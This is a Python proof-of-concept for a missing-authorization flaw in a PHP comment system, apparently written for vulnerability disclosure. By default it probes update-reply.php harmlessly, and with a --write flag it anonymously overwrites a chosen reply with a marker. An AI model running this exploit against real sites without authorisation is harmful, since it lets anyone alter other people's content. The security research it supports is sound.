#!/usr/bin/env python3
"""
V-5 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated modification of any reply (CWE-862 Missing Authorization)

Type        : CWE-862 (also CWE-306)
Component   : endpoint/update-reply.php:5-17
Affected    : 1.0 (nid 16994)
Why it works: update-reply.php reads tbl_reply_id/replier/reply from $_POST and runs
              UPDATE tbl_reply SET ... WHERE tbl_reply_id = :id with no session, no CSRF token
              and no ownership check.

Modes
  default  read-only probe (id 999999 -> UPDATE matches 0 rows)
  --write  rewrites the given reply to a synthetic marker (lab only)
"""
import argparse
import sys
import urllib.parse
import urllib.request

MARK = "audit-v5-rewrite"


def http(url, data=None, timeout=20):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--reply-id", type=int, default=1)
    ap.add_argument("--write", action="store_true")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    rid = a.reply_id if a.write else 999999
    st, body = http(base + "/endpoint/update-reply.php",
                    {"tbl_reply_id": rid, "replier": MARK, "reply": MARK + "-body"})
    if st in (301, 302) or "login" in body.lower()[:400]:
        print("[+] not vulnerable: login required")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2
    if "Reply Updated Successfully" in body or "updated" in body.lower():
        print("[*] anonymous UPDATE executed (HTTP 200, success alert)")
        if not a.write:
            print("[?] probe id=999999 affected 0 rows; re-run with --write on a lab to confirm")
            return 2
        st2, page = http(base + "/index.php")
        print("[1] VULNERABLE: reply %d rewritten anonymously" % rid if MARK in page else
              "[?] marker not visible in index.php")
        return 1 if MARK in page else 2
    print("[?] no success indicator (HTTP 200)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
